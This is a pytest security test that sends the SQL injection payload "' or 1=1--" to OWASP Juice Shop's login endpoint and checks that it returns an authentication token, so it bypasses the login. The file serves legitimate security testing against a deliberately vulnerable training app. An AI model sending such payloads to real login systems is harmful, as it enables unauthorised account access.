import pytest

from src.api.client import ApiClient


@pytest.mark.security
def test_sql_injection_payload_in_login_bypasses_authentication(api_client: ApiClient) -> None:
    # Juice Shop's login query is built with raw string concatenation (the "Login Admin"
    # challenge); a classic boolean-based payload authenticates as the first seeded user.
    response = api_client.post(
        "/rest/user/login", data={"email": "' or 1=1--", "password": "anything"}
    )

    assert response.status == 200
    assert response.json()["authentication"]["token"]
